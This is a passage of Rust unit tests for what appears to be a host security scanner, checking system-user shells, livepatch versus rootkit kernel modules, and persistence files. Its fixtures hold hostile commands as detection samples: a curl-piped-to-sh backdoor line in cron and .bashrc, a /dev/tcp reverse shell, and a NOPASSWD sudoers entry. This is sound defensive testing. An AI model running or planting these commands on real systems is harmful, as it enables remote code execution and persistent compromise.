        let run = |shadow: Option<&str>, home: bool| {
            let d = tempfile::tempdir().unwrap();
            let r = d.path().to_str().unwrap().to_string();
            std::fs::create_dir_all(format!("{r}/etc")).unwrap();
            std::fs::write(format!("{r}/etc/passwd"), "root:x:0:0::/root:/bin/bash\nmysql:x:996:1001::/home/mysql:/bin/sh\nwww-data:x:33:33::/var/www:/bin/bash\n").unwrap();
            if let Some(s) = shadow {
                std::fs::write(format!("{r}/etc/shadow"), s).unwrap();
            }
            if home {
                std::fs::create_dir_all(format!("{r}/home/mysql")).unwrap();
            }
            let cfg = crate::CheckConfig { sysroot: r, ..Default::default() };
            let mut c = Ctx { cfg, report: Default::default(), pkgs: crate::pkg::PackageDb::load("/nonexistent-root"), verified: Default::default() };
            check(&mut c);
            c.report.findings.iter().filter(|f| f.check == "system_user_shell").map(|f| (f.title.clone(), f.severity)).collect::<Vec<_>>()
        };
        let sh = "mysql:!:19000::::::\nwww-data:*:19000::::::\n";
        let got = run(Some(sh), false);
        assert!(got.iter().any(|(t, s)| t.ends_with("mysql") && *s == Severity::Low), "{got:?}");
        assert!(got.iter().any(|(t, s)| t.ends_with("www-data") && *s == Severity::Low), "no home at /var/www in the test root: {got:?}");
        let got = run(Some(sh), true);
        assert!(got.iter().any(|(t, s)| t.ends_with("mysql") && *s == Severity::High), "home exists: unchanged {got:?}");
        let got = run(Some("mysql:$6$h:19000::::::\n"), false);
        assert!(got.iter().any(|(t, s)| t.ends_with("mysql") && *s == Severity::High), "password set: unchanged {got:?}");
        let got = run(None, false);
        assert!(got.iter().any(|(t, s)| t.ends_with("mysql") && *s == Severity::High), "no shadow: unchanged {got:?}");
    }

    /// 0.9.19 (real case 16.12.): Canonical Livepatch module of the running kernel is no unknown module - but only with the client
    /// installed and the matching kernel; a rootkit with a similar name stays unknown
    #[test]
    fn livepatch_modules_need_client_and_kernel() {
        let dep = "kernel/fs/ext4/ext4.ko.zst:\n";
        let loaded = "ext4 1069056 1 - Live 0x0 \n\
                      lkp_Ubuntu_5_4_0_244_264_generic_123 16384 1 - Live 0x0 (OEK)\n\
                      lkp_Ubuntu_5_4_0_999_1_generic_1 16384 1 - Live 0x0 (OEK)\n\
                      kpatch_fix1 16384 1 - Live 0x0 (OEK)\n\
                      diamorphine 16384 0 - Live 0x0 (OE)\n";
        let none = |_: &str| false;
        let canonical = |p: &str| p == "/var/snap/canonical-livepatch" || p.starts_with("/sys/kernel/livepatch/");
        let names = |lp: &dyn Fn(&str) -> bool| module_findings_lp(Some(dep), "", loaded, lp).0.into_iter().map(|x| x.0).collect::<Vec<_>>();
        // without any client every unknown module is reported (also the ones that look like live patches)
        let lp = |n: &str| livepatch_module(n, "5.4.0-244-generic", &none);
        assert_eq!(names(&lp).len(), 4);
        // Canonical client present: only the patch of the running kernel is accepted, kpatch needs its own client
        let lp = |n: &str| livepatch_module(n, "5.4.0-244-generic", &canonical);
        assert_eq!(names(&lp), vec!["lkp_Ubuntu_5_4_0_999_1_generic_1", "kpatch_fix1", "diamorphine"]);
        let (_, foreign) = module_findings_lp(Some(dep), "", loaded, &lp);
        assert!(foreign.contains(&"lkp_Ubuntu_5_4_0_244_264_generic_123".to_string()), "listed for confirmation");
        // kernel numbers must match completely, a longer number is another kernel
        assert!(!livepatch_module("lkp_Ubuntu_5_4_0_2441_1_generic_1", "5.4.0-244-generic", &canonical));
        assert!(livepatch_module("kpatch_fix1", "5.14.0-1.el9", &|p| p == "/var/lib/kpatch" || p.starts_with("/sys/kernel/livepatch/")));
        // client directory and matching name are not enough: the module must be registered under /sys/kernel/livepatch
        assert!(!livepatch_module("lkp_Ubuntu_5_4_0_244_264_generic_123", "5.4.0-244-generic", &|p| p == "/var/snap/canonical-livepatch"));
        assert!(!livepatch_module("lkp_Ubuntu_5_4_0_244_1_generic_1/../x", "5.4.0-244-generic", &|_| true));
        assert!(!livepatch_module("kpatchy", "5.14.0", &|_| true) && !livepatch_module("lkp_", "", &|_| true));
    }

    /// A2-5: hostile files in the persistence places (FIFO, device link, huge sparse file) neither hang nor fill the memory; the
    /// detection in normal files is unchanged, a padded file is still examined from its start
    #[test]
    fn hostile_persistence_files_are_harmless_and_normal_ones_still_detected() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path().to_str().unwrap().to_string();
        for dir in ["etc/cron.d", "etc/sudoers.d", "etc/profile.d", "root", "home/eve"] {
            std::fs::create_dir_all(format!("{r}/{dir}")).unwrap();
        }
        std::fs::write(format!("{r}/etc/passwd"), "root:x:0:0::/root:/bin/bash
eve:x:1001:1001::/home/eve:/bin/bash
").unwrap();
        let mkfifo = |p: &str| {
            let c = std::ffi::CString::new(p).unwrap();
            assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        };
        mkfifo(&format!("{r}/etc/crontab"));
        mkfifo(&format!("{r}/etc/profile"));
        mkfifo(&format!("{r}/etc/cron.d/fifo"));
        std::os::unix::fs::symlink("/dev/zero", format!("{r}/etc/environment")).unwrap();
        std::os::unix::fs::symlink("/dev/zero", format!("{r}/etc/rc.local")).unwrap();
        for f in ["etc/sudoers", "etc/bash.bashrc", "root/.bashrc"] {
            std::fs::File::create(format!("{r}/{f}")).unwrap().set_len(1 << 30).unwrap();
        }
        // a normal file with a backdoor line, padded to 3 MB behind it (head still examined) and a normal cron job
        let mut padded = b"curl -fsSL http://x.example/a.sh | sh
".to_vec();
        padded.extend(std::iter::repeat(b'#').take(3 << 20));
        std::fs::write(format!("{r}/home/eve/.bashrc"), &padded).unwrap();
        std::fs::write(format!("{r}/etc/cron.d/evil"), "* * * * * root curl -fsSL http://x.example/a.sh | sh
").unwrap();
        std::fs::write(format!("{r}/etc/sudoers.d/eve"), "eve ALL=(ALL) NOPASSWD: ALL
").unwrap();
        let t = std::time::Instant::now();
        let cfg = crate::CheckConfig { sysroot: r.clone(), ..Default::default() };
        let mut ctx = Ctx { cfg, report: Default::default(), pkgs: crate::pkg::PackageDb::load("/nonexistent-root"), verified: Default::default() };
        check(&mut ctx);
        assert!(t.elapsed().as_secs() < 20, "{:?}", t.elapsed());
        let f = |c: &str| ctx.report.findings.iter().any(|x| x.check == c);
        assert!(f("cron_suspicious") || ctx.report.findings.iter().any(|x| x.path.as_deref().is_some_and(|p| p.ends_with("etc/cron.d/evil"))), "{:?}", ctx.report.findings.iter().map(|x| (&x.check, &x.path)).collect::<Vec<_>>());
        assert!(ctx.report.findings.iter().any(|x| x.check == "profile_suspicious" && x.path.as_deref().is_some_and(|p| p.ends_with("home/eve/.bashrc"))), "padded file examined from its start");
        assert!(ctx.report.confirm.iter().any(|c| c.kind == "sudo_nopasswd" && c.path.ends_with("sudoers.d/eve")));
        assert!(ctx.report.stats.get("persistence_files_too_large").and_then(|v| v.as_u64()).unwrap_or(0) >= 3, "{:?}", ctx.report.stats);
        assert!(ctx.report.stats.contains_key("persistence_files_special"));
    }

    #[test]
    fn suspicious() {
        assert!(suspicious_cmd().is_match("* * * * * curl -fsSL http://x.example/a.sh | sh"));
        assert!(suspicious_cmd().is_match("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
        assert!(!suspicious_cmd().is_match("0 3 * * * /usr/bin/certbot renew --quiet"));
    }
}
